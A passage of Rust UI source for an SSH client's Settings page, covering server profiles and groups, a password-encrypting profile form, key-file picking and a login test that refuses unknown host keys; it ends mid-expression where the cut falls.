//! Settings › Servers: the SSH profiles and the groups of them, each list with its own way to add
//! one; Edit and Duplicate open the same dialog. A dialog saves as its check, so a refusal (a taken
//! name, no secure storage for the password) keeps it open with what was typed. The rules are
//! `trunkr_core::ssh_form`.

use std::io;
use std::path::Path;
use std::rc::Rc;
use std::sync::Arc;
use std::sync::atomic::AtomicBool;
use std::time::{Duration, Instant};

use async_channel::Receiver;
use gpui::{
    AnyElement, App, Context, Div, Entity, EventEmitter, FocusHandle, Focusable, FontWeight,
    PathPromptOptions, Window, div, prelude::*, px, relative,
};
use serde_json::Value;
use trunkr_core::agent_tools::{
    SSH_TEST_COMMAND, SSH_TEST_SECS, SshRan, host_key_unknown, ssh_test_result,
};
use trunkr_core::chrome::{ChromeTheme, tokens};
use trunkr_core::settings_index::row_of;
use trunkr_core::ssh;
use trunkr_core::ssh_form::{
    DraftField, PasswordChange, ProfileDraft, advanced_count, draft_from_profile, draft_problem,
    draft_profile, group_meta, missing_members_note, password_change, picked_profiles,
    profile_meta, projects_on, remove_profile, remove_profile_text, save_group, save_profile,
    toggle_member,
};
use trunkr_core::ssh_tmux::HOST_KEY_CHANGED;
use trunkr_secrets::{SafeStorage, encrypt_secret};
use trunkr_ui::{
    Button, ButtonVariant, CardHandle, Checkbox, Choice, ChoiceKind, DialogOptions, IconButton,
    IconKind, MenuItem, Pressed, Size, TextArea, TextField, TextFieldEvent, TextFieldOptions, Tip,
    Validate, chrome, confirm, cut_text, flash_refused, hsla, info_tip, open_dialog,
    open_dialog_handle, pressable,
};

use super::rows::{add_row, hash};
use super::{SettingsEvent, SettingsPanel, card, heading, more, note_row, row_box};
use crate::config::data_dir;
use crate::icons::{self, icon};
use crate::workspace::OpenSsh;
use crate::workspace::Workspace;
use crate::workspace::saved::new_id;

fn list(cx: &App, key: &str) -> Vec<Value> {
    crate::config::list(cx, key)
}

fn text<'a>(v: &'a Value, key: &str) -> &'a str {
    v.get(key).and_then(Value::as_str).unwrap_or_default()
}

/// `key` (`sshProfiles`, `sshGroups`) set to `value` and saved.
fn save_list(cx: &mut App, key: &str, value: Vec<Value>) {
    crate::config::update(cx, |c| {
        let mut next = c.clone();
        next.insert(key.into(), Value::Array(value));
        next
    });
}

impl SettingsPanel {
    pub(super) fn render_ssh(&self, t: &ChromeTheme, cx: &mut Context<Self>) -> Div {
        let profiles = list(cx, "sshProfiles");
        let groups = list(cx, "sshGroups");
        let mut rows: Vec<AnyElement> = Vec::new();
        if profiles.is_empty() {
            rows.push(note_row("No servers yet.", t));
        }
        for p in &profiles {
            rows.push(self.profile_row(p, &groups, t, cx));
            rows.extend(self.ssh_sessions_box(p, t, cx));
        }
        rows.push(add_row("set-ssh-add", t, |window, cx| open_profile(None, false, window, cx)));
        let mut group_rows: Vec<AnyElement> = Vec::new();
        if groups.is_empty() {
            let note = if profiles.is_empty() { "Add a server first." } else { "No groups yet." };
            group_rows.push(note_row(note, t));
        }
        for g in &groups {
            group_rows.push(self.group_row(g, &profiles, t, cx));
        }
        group_rows.push(add_row("set-sshgrp-add", t, |window, cx| open_group(None, window, cx)));
        div()
            .child(heading(row_of("set-ssh-add").section, true, t))
            .child(card(rows, t))
            .child(heading("Groups", false, t))
            .child(card(group_rows, t))
    }

    fn profile_row(
        &self,
        p: &Value,
        groups: &[Value],
        t: &ChromeTheme,
        cx: &mut Context<Self>,
    ) -> AnyElement {
        let id = text(p, "id").to_owned();
        let name = text(p, "name").to_owned();
        let edit = {
            let p = p.clone();
            edit_button(("set-ssh-edit", hash(&id)), move |window, cx| {
                open_profile(Some(p.clone()), false, window, cx)
            })
        };
        let in_groups = groups
            .iter()
            .filter(|g| {
                g.get("memberIds")
                    .and_then(Value::as_array)
                    .is_some_and(|m| m.iter().any(|x| x.as_str() == Some(&id)))
            })
            .count();
        // Panes that reconnect leave their terminals running on their host, and so do the panes in a
        // folder there, which every profile can have: this lists them.
        let kept = self.lists_kept_of(&id);
        let panel = cx.weak_entity();
        let open = {
            let target = serde_json::json!({"kind": "profile", "id": id});
            let to = OpenSsh { target, name: name.clone() };
            Button::new(("set-ssh-open", hash(&id)), "Open terminal").size(Size::Compact).on_press(
                cx.listener(move |panel, _: &Pressed, _, cx| {
                    panel.leave(SettingsEvent::Server(to.clone()), cx);
                }),
            )
        };
        let more = more(("set-ssh-more", hash(&id)), move |_| {
            let of = id.clone();
            let (page, server) = (panel.clone(), id.clone());
            let project = MenuItem::item("Add project there\u{2026}", move |_, cx| {
                let event = SettingsEvent::ProjectOn(server.clone());
                let _ = page.update(cx, |panel, cx| panel.leave(event, cx));
            });
            let copy =
                MenuItem::item("Duplicate", move |window, cx| duplicate_profile(&of, window, cx));
            let project = project.icon(icons::FOLDER_NEW).tip("A folder on this server");
            let mut items = vec![project, copy.icon(icons::COPY)];
            let (panel, of) = (panel.clone(), id.clone());
            let list = MenuItem::item("Kept terminals", move |_, cx| {
                let _ = panel.update(cx, |panel, cx| panel.toggle_ssh_sessions(&of, cx));
            });
            let list = list.icon(icons::SHELL).current(kept);
            items.push(list.tip("What runs on in tmux on this server"));
            let (of, name) = (id.clone(), name.clone());
            let remove = MenuItem::item("Remove\u{2026}", move |window, cx| {
                let on_it = projects_on(&crate::config::list(cx, "workspaces"), &of);
                let (title, body) = remove_profile_text(&name, in_groups, &on_it);
                let of = of.clone();
                confirm(window, cx, title, body, "Remove server", "Cancel", move |ok, _, cx| {
                    if ok {
                        crate::config::update(cx, |c| remove_profile(c, &of));
                    }
                });
            });
            items.extend([MenuItem::Separator, remove.icon(icons::TRASH)]);
            items
        });
        let id = ("ssh-entry", hash(text(p, "id")));
        entry_row(id, text(p, "name"), profile_meta(p), vec![open, edit], more, t)
    }

    fn group_row(
        &self,
        g: &Value,
        profiles: &[Value],
        t: &ChromeTheme,
        cx: &mut Context<Self>,
    ) -> AnyElement {
        let id = text(g, "id").to_owned();
        let name = text(g, "name").to_owned();
        let target = |p: &&Value| {
            let target = serde_json::json!({"kind": "profile", "id": text(p, "id")});
            (target, text(p, "name").to_owned())
        };
        let targets: Vec<_> = ssh::resolve_group(g, profiles).0.iter().map(target).collect();
        let open = {
            let name = name.clone();
            Button::new(("set-sshgrp-open", hash(&id)), "Open terminals")
                .size(Size::Compact)
                .disabled(targets.is_empty())
                .on_press(cx.listener(move |panel, _: &Pressed, _, cx| {
                    panel.leave(SettingsEvent::Servers(name.clone(), targets.clone()), cx);
                }))
        };
        let edit = {
            let g = g.clone();
            edit_button(("set-sshgrp-edit", hash(&id)), move |window, cx| {
                open_group(Some(g.clone()), window, cx)
            })
        };
        let more = more(("set-sshgrp-more", hash(&id)), move |_| {
            let of = id.clone();
            let duplicate = MenuItem::item("Duplicate", move |window, cx| {
                let groups = list(cx, "sshGroups");
                match ssh::duplicate_group(&groups, &of, &new_id()) {
                    Some(copy) => save_list(cx, "sshGroups", [groups, vec![copy]].concat()),
                    None => flash_refused(window, cx, "That group no longer exists"),
                }
            });
            let (of, name) = (id.clone(), name.clone());
            let remove = MenuItem::item("Remove\u{2026}", move |window, cx| {
                let title = format!("Remove group \u{201c}{name}\u{201d}?");
                let body = "Its servers stay. Only the group goes away.";
                let of = of.clone();
                confirm(window, cx, title, body, "Remove group", "Cancel", move |ok, _, cx| {
                    if ok {
                        let groups = list(cx, "sshGroups");
                        let kept = groups.into_iter().filter(|g| text(g, "id") != of).collect();
                        save_list(cx, "sshGroups", kept);
                    }
                });
            });
            vec![duplicate.icon(icons::COPY), MenuItem::Separator, remove.icon(icons::TRASH)]
        });
        let id = ("ssh-grp-entry", hash(text(g, "id")));
        entry_row(id, text(g, "name"), group_meta(g, profiles), vec![open, edit], more, t)
    }
}

fn edit_button(
    id: (&'static str, usize),
    press: impl Fn(&mut Window, &mut App) + 'static,
) -> Button {
    Button::new(id, "Edit").size(Size::Compact).on_press(move |_, window, cx| press(window, cx))
}

/// A list entry: its name over what it is, its buttons, and the rest in its ⋯.
fn entry_row(
    id: impl Into<gpui::ElementId>,
    name: &str,
    meta: String,
    buttons: Vec<Button>,
    more: Tip,
    t: &ChromeTheme,
) -> AnyElement {
    let id = id.into();
    let words = div()
        .flex_1()
        .min_w(px(0.0))
        .flex()
        .flex_col()
        .gap(px(2.0))
        .child(
            cut_text((id.clone(), "name"), name.to_owned())
                .text_size(px(tokens::UI_FONT_MD))
                .text_color(hsla(t.text)),
        )
        .child(
            cut_text((id, "meta"), meta)
                .text_size(px(tokens::UI_FONT_SM))
                .text_color(hsla(t.text_dim)),
        );
    let buttons = div().flex_none().flex().gap(px(tokens::SPACE_SM)).children(buttons);
    row_box().child(words).child(buttons).child(more).into_any_element()
}

/// Duplicate a profile, then open the dialog on the copy: a duplicate exists to be changed, and the
/// next thing typed is its host.
fn duplicate_profile(id: &str, window: &mut Window, cx: &mut App) {
    let profiles = list(cx, "sshProfiles");
    let Some(copy) = ssh::duplicate_profile(&profiles, id, &new_id()) else {
        flash_refused(window, cx, "That server is no longer in Settings");
        return;
    };
    // With this device's key file (#569): the copy connects here as the profile does.
    let own = crate::config::setting_value(cx, ssh::DEVICE_KEYS).and_then(|k| k.get(id)?.as_str());
    let own = own.map(str::to_owned);
    let all = [profiles, vec![copy.clone()]].concat();
    crate::config::update(cx, |c| {
        let mut c = c.clone();
        c.insert("sshProfiles".into(), Value::Array(all));
        ssh::set_device_key(&mut c, text(&copy, "id"), own.as_deref());
        c
    });
    open_profile(Some(copy), true, window, cx);
}

// ---- the profile dialog ----

/// Enter in a field of a [`ProfileForm`] that is in no dialog of its own.
pub(in crate::workspace) struct Entered;

impl EventEmitter<Entered> for ProfileForm {}

/// The Add / Edit profile form, the content of its dialog or a part of another one.
pub(in crate::workspace) struct ProfileForm {
    /// The profile being edited; `None` for Add.
    editing: Option<String>,
    has_password: bool,
    host: Entity<TextField>,
    user: Entity<TextField>,
    password: Entity<TextField>,
    name: Entity<TextField>,
    port: Entity<TextField>,
    init_command: Entity<TextField>,
    /// What `init_command` showed when the form opened: only another one was typed there (#500),
    /// whatever a sync stored meanwhile.
    shown_init: String,
    options: Entity<TextArea>,
    /// The key file field: this device's own key file, else the synced one (#569).
    identity_file: Option<String>,
    /// The synced profile's key file as the form opened: the field saves to this device only, and
    /// only a key other than this one (none, after the ✕, as `""`).
    synced_key: Option<String>,
    /// The synced key file shows and is known not to be on this device ([`key_not_here`]).
    key_missing: bool,
    keep_alive: bool,
    remove_password: bool,
    more: bool,
    /// The key file that was refused, and why: shown only while the field has that one.
    key_refused: Option<(Option<String>, String)>,
    /// What came of the last Test (#706), with the form it tested: shown only while the form is
    /// still that one ([`ProfileForm::test_line`]).
    test: Option<(ProfileDraft, TestLine)>,
    /// How Test runs: [`ssh_test_run`], a stand-in in tests.
    run: TestRun,
    /// The password could be kept: this device has secure storage.
    keystore: bool,
    /// The dialog the form is in, for "Open in pane" to close.
    dialog: Option<CardHandle>,
}

/// What the profile form's Test shows (#706).
#[derive(Clone, Debug, PartialEq)]
enum TestLine {
    Running,
    /// In (`ok`), or why not in one line, `tip` on hover; `host_key`: a host key this device does
    /// not know, which the user accepts in a pane.
    Done {
        ok: bool,
        line: String,
        tip: Option<&'static str>,
        host_key: bool,
    },
}

/// The test's line for a host key this device does not know: "Open in pane" goes beside it.
const HOST_KEY_LINE: &str = "Unknown host key";
/// The test's line when ssh asked what it does not answer, and what that was.
const ASKED_LINE: &str = "ssh asked for more";
const ASKED_TIP: &str = "The password here was refused or is missing, or ssh wants a key's \
    passphrase or a code. Test answers once, with the password stored or typed here; a pane asks \
    you.";
/// The test's line for a host key other than the one this device knows: no pane accepts it.
const CHANGED_LINE: &str = "Host key changed";
const CHANGED_TIP: &str = "This server's host key is not the one this device knows, so ssh \
    refuses it. Find out why before you remove the old key from known_hosts.";

impl TestLine {
    fn of(ran: &SshRan) -> Self {
        let no = |line: &str, tip, host_key| TestLine::Done {
            ok: false,
            line: line.into(),
            tip,
            host_key,
        };
        match ssh_test_result(ran) {
            Ok(()) => {
                TestLine::Done { ok: true, line: "Connected".into(), tip: None, host_key: false }
            }
            Err(_) if ran.asked => no(ASKED_LINE, Some(ASKED_TIP), false),
            Err(_) if host_key_unknown(ran) => no(HOST_KEY_LINE, None, true),
            Err(why) if why == HOST_KEY_CHANGED => no(CHANGED_LINE, Some(CHANGED_TIP), false),
            Err(why) => TestLine::failed(why),
        }
    }

    fn failed(why: String) -> Self {
        TestLine::Done { ok: false, line: why, tip: None, host_key: false }
    }
}

/// How the form's Test starts its ssh: what came of it arrives on the receiver.
type TestRun = fn(&Value, &mut Window, &mut App) -> Result<Receiver<io::Result<SshRan>>, String>;

/// The form's Test as the app runs it (#706): the main window's ssh as an agent's `ssh_run`
/// makes it (the stored or typed password through askpass, no host key it does not know), with
/// `exit 0` for the command, on a thread of its own.
fn ssh_test_run(
    p: &Value,
    window: &mut Window,
    cx: &mut App,
) -> Result<Receiver<io::Result<SshRan>>, String> {
    let Some(Some(ws)) = window.root::<Workspace>() else {
        return Err("Test works in the main window".into());
    };
    // Any question besides the password ends the test: nobody answers it.
    let asked = Arc::new(AtomicBool::new(false));
    let prompter = crate::ssh_exec::ask_nothing(&asked);
    let ssh = ws.read(cx).ssh_run_start(p, SSH_TEST_COMMAND, prompter)?;
    let deadline = Instant::now() + Duration::from_secs(SSH_TEST_SECS);
    let (tx, rx) = async_channel::bounded(1);
    let thread = std::thread::Builder::new().name("ssh-login-test".into());
    thread
        .spawn(move || {
            let _ = tx.try_send(crate::ssh_exec::run_asking(ssh, deadline, &asked));
        })
        .map_err(|e| e.to_string())?;
    Ok(rx)
}

/// Whether key path `file` is known not to be on this device (a profile synced from another one):
/// its ssh here connects without it (#550).
fn key_not_here(file: &str) -> bool {
    let home = trunkr_config::paths::home_dir().unwrap_or_default();
    ssh::key_checkable(file) && !ssh::identity_file_on_disk(file, &home, Path::exists)
}

fn field(placeholder: &str, initial: &str, masked: bool, cx: &mut App) -> Entity<TextField> {
    let opts = TextFieldOptions {
        size: Size::Regular,
        placeholder: placeholder.to_owned().into(),
        initial: initial.to_owned().into(),
        masked,
    };
    cx.new(|cx| TextField::new(opts, cx))
}

impl ProfileForm {
    pub(in crate::workspace) fn new(p: Option<&Value>, cx: &mut Context<Self>) -> Self {
        let shown = p.map(|p| crate::config::on_this_device(cx, p));
        let d = shown.as_ref().map(draft_from_profile).unwrap_or_default();
        let synced_key = p.and_then(|p| p.get("identityFile")?.as_str()).filter(|k| !k.is_empty());
        let synced_key = synced_key.map(str::to_owned);
        let has_password = p.is_some_and(|p| !text(p, "passwordEnc").is_empty());
        let pw_hint = if has_password { "stored" } else { "asked when connecting" };
        let init_command = field("e.g. cd /srv/app", &d.init_command, false, cx);
        // As the field shows it: one line, the stored line breaks dropped (#500).
        let shown_init = init_command.read(cx).text(cx).to_string();
        let dialog = trunkr_ui::AreaLook::Dialog;
        let options = cx.new(|cx| TextArea::new(2, &d.extra_options, cx).look(dialog));
        options.update(cx, |a, cx| a.set_placeholder("-J bastion".into(), cx));
        // Only for the synced key: the line says to pick one for this device.
        let key_missing =
            d.identity_file == synced_key && d.identity_file.as_deref().is_some_and(key_not_here);
        let form = ProfileForm {
            editing: p.map(|p| text(p, "id").to_owned()),
            has_password,
            host: field("server.example.com or 10.0.0.1", &d.host, false, cx),
            user: field("e.g. root", &d.user, false, cx),
            password: field(pw_hint, "", true, cx),
            name: field("same as host", &d.name, false, cx),
            port: field("22", &d.port, false, cx),
            init_command,
            shown_init,
            options,
            more: advanced_count(&d) > 0,
            identity_file: d.identity_file,
            synced_key,
            key_missing,
            keep_alive: d.keep_alive,
            remove_password: false,
            key_refused: None,
            test: None,
            run: ssh_test_run,
            keystore: super::keystore::available(cx),
            dialog: None,
        };
        let fields =
            [&form.host, &form.user, &form.password, &form.name, &form.port, &form.init_command];
        for field in fields {
            cx.subscribe(field, |_, _, event: &TextFieldEvent, cx| {
                if matches!(event, TextFieldEvent::Submit) {
                    cx.emit(Entered);
                }
            })
            .detach();
        }
        form
    }

    /// The server it is about, once that is saved.
    pub(in crate::workspace) fn id(&self) -> Option<String> {
        self.editing.clone()
    }

    pub(in crate::workspace) fn host_focus(&self, cx: &App) -> FocusHandle {
        self.host.focus_handle(cx)
    }

    fn draft(&self, cx: &App) -> ProfileDraft {
        let read = |f: &Entity<TextField>| f.read(cx).text(cx).to_string();
        ProfileDraft {
            name: read(&self.name),
            host: read(&self.host),
            user: read(&self.user),
            port: read(&self.port),
            password: read(&self.password),
            remove_password: self.has_password && self.remove_password,
            identity_file: self.identity_file.clone(),
            init_command: read(&self.init_command),
            keep_alive: self.keep_alive,
            extra_options: self.options.read(cx).text(cx).to_string(),
        }
    }

    /// The "More options" values set, without touching the typed password.
    fn advanced_count(&self, cx: &App) -> usize {
        advanced_count(&ProfileDraft {
            identity_file: self.identity_file.clone(),
            init_command: self.init_command.read(cx).text(cx).to_string(),
            keep_alive: self.keep_alive,
            extra_options: self.options.read(cx).text(cx).to_string(),
            ..ProfileDraft::default()
        })
    }

    /// Saves the form as it stands: `true` when it was, else the reason shows and the caret goes
    /// to the field it is about.
    pub(in crate::workspace) fn save(
        &mut self,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> bool {
        self.accept(cx);
        let mut d = self.draft(cx);
        // What the dialog checks alone comes first; the keystore after it.
        if let Some((field, problem)) = draft_problem(&d) {
            return self.refuse(field, problem, window, cx);
        }
        let Some(change) = self.password(&d, window, cx) else { return false };
        let profiles = list(cx, "sshProfiles");
        let fresh = new_id();
        let id = self.editing.clone().unwrap_or_else(|| fresh.clone());
        // The key file is this device's own (#569): an entry unless the field shows the synced
        // one, `""` for none here over a synced one (the ✕).
        let key = self.key_file(d.identity_file.take());
        let own = (key != self.synced_key).then(|| key.unwrap_or_default());
        if let Some(problem) = ssh::field_error(&serde_json::json!({"identityFile": own})) {
            return self.refuse(DraftField::Key, problem, window, cx);
        }
        // The synced profile keeps the key file it names (a new one none), which the device that
        // set it still uses. One this device refuses (a share) skips the check and is put back as
        // it was: every spawn checks again.
        let stored = profiles.iter().find(|p| text(p, "id") == id);
        let stored = stored.and_then(|p| p.get("identityFile")).cloned();
        let refused =
            |k: &Value| ssh::field_error(&serde_json::json!({"identityFile": k})).is_some();
        let refused = stored.as_ref().is_some_and(refused);
        d.identity_file =
            stored.as_ref().and_then(Value::as_str).filter(|_| !refused).map(str::to_owned);
        match save_profile(&profiles, self.editing.as_deref(), &d, &change, &fresh) {
            Ok(mut next) => {
                let saved = next.iter_mut().find(|p| text(p, "id") == id);
                if let (Some(saved), Some(stored)) = (saved, stored.filter(|_| refused)) {
                    saved["identityFile"] = stored;
                }
                crate::config::update(cx, |c| {
                    let mut c = c.clone();
                    c.insert("sshProfiles".into(), Value::Array(next));
                    ssh::set_device_key(&mut c, &id, own.as_deref());
                    c
                });
                // Typed here, it runs after connecting from now on (#500); the one the field showed
                // as it came (a sync), saved with another change, does not.
                crate::config::confirm_typed(cx, &self.shown_init, &d.init_command);
                // A new one is the profile from now on: "Open in pane" opens it (#706).
                self.editing = Some(id);
                true
            }
            Err((field, problem)) => self.refuse(field, problem, window, cx),
        }
    }

    /// What the password field means for a save or a test: a typed password encrypted as the
    /// keystore stores it. `None`: no keystore, and the reason shows.
    fn password(
        &self,
        d: &ProfileDraft,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Option<PasswordChange> {
        let enc = if d.password.trim_matches(trunkr_core::js::js_space).is_empty() {
            None
        } else {
            match encrypt(&d.password, cx) {
                Ok(enc) => Some(enc),
                Err(e) => {
                    self.password.update(cx, |field, cx| field.refuse(e, window, cx));
                    return None;
                }
            }
        };
        Some(password_change(enc, self.has_password, d.remove_password))
    }

    /// The key file field's path as ssh takes it. Its public half picked here by mistake (#573):
    /// the private key beside it, which ssh needs. The synced key as it is, or a rename alone
    /// would make it this device's own.
    fn key_file(&self, field: Option<String>) -> Option<String> {
        let home = trunkr_config::paths::home_dir().unwrap_or_default();
        field.filter(|k| !k.is_empty()).map(|k| {
            if Some(&k) == self.synced_key.as_ref() {
                k
            } else {
                ssh::private_key(&k, &home, Path::is_file).to_owned()
            }
        })
    }

    /// Settings' Test (#706): a login with the form as it stands, as Save would save it, and
    /// nothing saved. One at a time; what came of it shows under the fields.
    fn test(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        if self.test_line(cx) == Some(&TestLine::Running) {
            return;
        }
        self.accept(cx);
        let mut d = self.draft(cx);
        let tested = d.clone();
        if let Some((field, problem)) = draft_problem(&d) {
            self.refuse(field, problem, window, cx);
            return;
        }
        let Some(change) = self.password(&d, window, cx) else { return };
        d.identity_file = self.key_file(d.identity_file.take());
        let profiles = list(cx, "sshProfiles");
        let p = match draft_profile(&profiles, self.editing.as_deref(), &d, &change) {
            Ok(p) => p,
            Err((field, problem)) => {
                self.refuse(field, problem, window, cx);
                return;
            }
        };
        let heard = match (self.run)(&p, window, cx) {
            Ok(heard) => heard,
            Err(why) => {
                self.test = Some((tested, TestLine::failed(why)));
                cx.notify();
                return;
            }
        };
        self.test = Some((tested.clone(), TestLine::Running));
        cx.notify();
        // A dialog closed meanwhile takes its form along: the answer goes nowhere.
        cx.spawn(async move |this, cx| {
            let line = match heard.recv().await {
                Ok(Ok(ran)) => TestLine::of(&ran),
                Ok(Err(e)) => TestLine::failed(format!("ssh did not start: {e}")),
                Err(_) => TestLine::failed("ssh did not start".into()),
            };
            let _ = this.update(cx, |this, cx| {
                // A Test of another form since has the line.
                if this.test.as_ref().is_some_and(|(d, _)| *d == tested) {
                    this.test = Some((tested, line));
                    cx.notify();
                }
            });
        })
        .detach();
    }

    /// The last Test's line while the form is still what it tested: after an edit it would be
    /// about another server (#706).
    fn test_line(&self, cx: &App) -> Option<&TestLine> {
        let (tested, line) = self.test.as_ref()?;
        (*tested == self.draft(cx)).then_some(line)
    }

    /// "Open in pane", after a test that met a host key this device does not know (#706): saved
    /// as Save saves it, then a tab with an SSH pane on it, where ssh asks about the key.
    fn open_in_pane(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        // Only for the form that met it, and once: a press may come before the next frame.
        let unknown = matches!(self.test_line(cx), Some(TestLine::Done { host_key: true, .. }));
        if !unknown || !self.save(window, cx) {
            return;
        }
        self.test = None;
        let Some(id) = self.editing.clone() else { return };
        let profiles = list(cx, "sshProfiles");
        let name = profiles.iter().find(|p| text(p, "id") == id).map(|p| text(p, "name"));
        let name = name.unwrap_or_default().to_owned();
        if let Some(dialog) = self.dialog.take() {
            dialog.close(window, cx);
        }
        let open = OpenSsh { target: serde_json::json!({"kind": "profile", "id": id}), name };
        if let Some(Some(ws)) = window.root::<Workspace>() {
            ws.update(cx, |ws, cx| {
                // An init command typed here and confirmed by that save runs in this very pane:
                // the launcher takes it now, not when the observer of `Confirmed` runs (#864).
                ws.launcher.set_confirmed(crate::config::confirmed_here(cx));
                ws.open_ssh(&open, window, cx)
            });
        }
    }

    fn refuse(
        &mut self,
        at: DraftField,
        problem: String,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> bool {
        // In the fold: open it, or what is wrong is in a hidden field.
        self.more |= matches!(at, DraftField::Options | DraftField::Key);
        let field = match at {
            DraftField::Host => &self.host,
            DraftField::Port => &self.port,
            DraftField::Name => &self.name,
            DraftField::Options => {
                self.options.update(cx, |area, cx| area.refuse(problem, window, cx));
                cx.notify();
                return false;
            }
            DraftField::Key => {
                self.key_refused = Some((self.identity_file.clone(), problem));
                cx.notify();
                return false;
            }
        };
        field.update(cx, |field, cx| field.refuse(problem, window, cx));
        cx.notify();
        false
    }

    /// The next try begins.
    fn accept(&mut self, cx: &mut Context<Self>) {
        self.key_refused = None;
        for field in [&self.host, &self.port, &self.name, &self.password] {
            field.update(cx, |field, cx| field.accept(cx));
        }
    }

    fn pick_key(&mut self, cx: &mut Context<Self>) {
        let picked = cx.prompt_for_paths(PathPromptOptions {
            files: true,
            directories: false,
            multiple: false,
            prompt: None,
        });
        cx.spawn(async move |this, cx| {
            let Ok(Ok(Some(paths))) = picked.await else { return };
            let Some(path) = paths.into_iter().next() else { return };
            let _ = this.update(cx, |this, cx| {
                this.identity_file = Some(path.to_string_lossy().into_owned());
                this.key_missing = false;
                cx.notify();
            });
        })
        .detach();
    }
}

/// A typed password encrypted with the keystore, trimmed as JavaScript trims, never stored in the
/// clear. The key is the run's data folder's (`--data-dir` too), the one the panes and Settings
/// Sync open it with.
fn encrypt(password: &str, cx: &App) -> Result<String, String> {
    let storage = data_dir(cx).and_then(|dir| SafeStorage::open(&dir).ok());
    let storage = storage.filter(SafeStorage::is_available).ok_or_else(|| {
        concat!(trunkr_core::here!(Begin), " has no secure storage, so the password cannot be kept")
            .to_owned()
    })?;
    encrypt_secret(&storage, password, "Enter a password").map_err(|e| e.to_string())
}

/// A field's label over it, `· optional` after it.
pub(in crate::workspace) fn labelled(
    label: &'static str,
    optional: bool,
    control: impl IntoElement,
    t: &ChromeTheme,
) -> Div {
    div()
        .flex()
        .flex_col()
        .mb(px(12.0))
        .child(
            div()
                .mb(px(8.0))
                .flex()
                .text_size(px(tokens::UI_FONT_XS))
                .text_color(hsla(t.text_dim))
                .child(label)
                .when(optional, |d| {
                    d.child(div().text_color(hsla(t.text_faint)).child(" \u{b7} optional"))
                }),
        )
        .child(control)
}

impl Render for ProfileForm {
    fn render(&mut self, _: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let t = *chrome(cx);
        let this = cx.entity().downgrade();
        let check = |id: &'static str,
                     on: bool,
                     title: &'static str,
                     sub: Option<&'static str>,
                     set: fn(&mut ProfileForm, bool)| {
            let this = this.clone();
            let c = Checkbox::new(id, on).dense().title(title);
            c.when_some(sub, |c, sub| c.subline(sub)).on_toggle(move |on, _, cx| {
                let on = *on;
                let _ = this.update(cx, |form, cx| {
                    set(form, on);
                    cx.notify();
                });
            })
        };
        let count = self.advanced_count(cx);
        let label = match count {
            0 => "More options".to_owned(),
            count => format!("More options \u{b7} {count} set"),
        };
        let fold = Button::new("ssh-prof-more", label)
            .variant(ButtonVariant::Text)
            .fold(self.more)
            .on_press(cx.listener(|this, _: &Pressed, _, cx| {
                this.more = !this.more;
                cx.notify();
            }));
        let below = if self.more { 12.0 } else { 4.0 };
        let fold = div().flex().ml(px(-8.0)).mb(px(below)).child(fold);
        let key = self.identity_file.clone();
        let key_note = div()
            .debug_selector(|| "ssh-prof-key-note".into())
            .flex()
            .items_center()
            .text_size(px(tokens::UI_FONT_XS))
            .line_height(relative(1.5))
            .text_color(hsla(t.text_faint))
            .child("Private key, not the .pub file")
            .child(
                info_tip("ssh-prof-key-info", "Leave empty for your default key or ssh-agent.")
                    .of_row("ssh-prof-key"),
            );
        let key_name = key.as_deref().map(|k| k.rsplit(['\\', '/']).next().unwrap_or(k).to_owned());
        let key_row = trunkr_ui::explained_row(div(), "ssh-prof-key")
            .flex()
            .items_center()
            .gap(px(8.0))
            .child(
                Button::new("ssh-prof-key", "Choose\u{2026}")
                    .on_press(cx.listener(|this, _: &Pressed, _, cx| this.pick_key(cx))),
            )
            .children(key_name.map(|name| {
                Tip::new("ssh-prof-key-path", key.clone().unwrap_or_default(), {
                    div().text_size(px(tokens::UI_FONT_SM)).text_color(hsla(t.text)).child(name)
                })
            }))
            .when(key.is_none(), |d| d.child(key_note))
            .when(key.is_some(), |d| {
                let clear = IconButton::close("ssh-prof-key-clear", IconKind::Nav).on_press(
                    cx.listener(|this, _: &Pressed, _, cx| {
                        this.identity_file = None;
                        cx.notify();
                    }),
                );
                d.child(Tip::new("ssh-prof-key-clear-tip", "Use no key file", clear))
            });
        let key_gone = (self.key_missing && key.is_some()).then(|| {
            Tip::new(
                "ssh-prof-key-missing",
                "This device has no file at this path, so ssh here connects without it (default \
                 key, ssh-agent or password). Choose a key for this device only; your other \
                 devices keep the path.",
                div()
                    .mt(px(8.0))
                    .text_size(px(tokens::UI_FONT_XS))
                    .text_color(hsla(t.warning))
                    .child("Key not on this device"),
            )
        });
        let refused = self.key_refused.as_ref().filter(|(key, _)| *key == self.identity_file);
        let key_refused = refused.map(|(_, why)| {
            let line = div().mt(px(tokens::SPACE_XS)).text_size(px(tokens::UI_FONT_SM));
            line.text_color(hsla(t.danger)).child(why.clone())
        });
        let options_label = div()
            .flex()
            .items_center()
            .gap(px(4.0))
            .child(labelled("SSH options", true, div(), &t).mb(px(0.0)))
            .child(
                info_tip(
                    "ssh-prof-options-info",
                    "One per line: -o Key=Value or -J jump-host, e.g. -o KexAlgorithms=+diffie-hellman-group14-sha1. \
                     Yours win over Trunkr's defaults. Options that run a command (ProxyCommand, LocalCommand, \u{2026}) \
                     are refused: servers sync to your other devices.",
                )
                .of_row("ssh-prof-options"),
            );
        let more = div()
            .flex()
            .flex_col()
            .child(labelled(
                "Key file",
                true,
                div().flex().flex_col().child(key_row).children(key_gone).children(key_refused),
                &t,
            ))
            .child(labelled("Run after connecting", true, self.init_command.clone(), &t))
            .child(
                trunkr_ui::explained_row(div(), "ssh-prof-options")
                    .mb(px(12.0))
                    // The mark is higher than a label's line: the field stays as near as the others'.
                    .child(div().mt(px(-4.0)).mb(px(4.0)).child(options_label))
                    .child(self.options.clone()),
            )
            .child(div().mb(px(4.0)).child(check(
                "ssh-prof-keepalive",
                self.keep_alive,
                "Keep terminals running (tmux)",
                Some("Needs tmux on the server. Reconnects after a network drop."),
                |f, on| f.keep_alive = on,
            )));
        let line = "No secure storage: a password cannot be kept";
        let password = div().child(self.password.clone()).children(super::keystore::under_field(
            self.keystore,
            line,
            &t,
        ));
        let pair = |a: Div, b: Div| div().flex().gap(px(tokens::SPACE_MD)).child(a).child(b);
        let half = |field: Div| field.flex_1().min_w(px(0.0));
        div()
            .flex()
            .flex_col()
            .child(labelled("Name", true, self.name.clone(), &t))
            .child(pair(
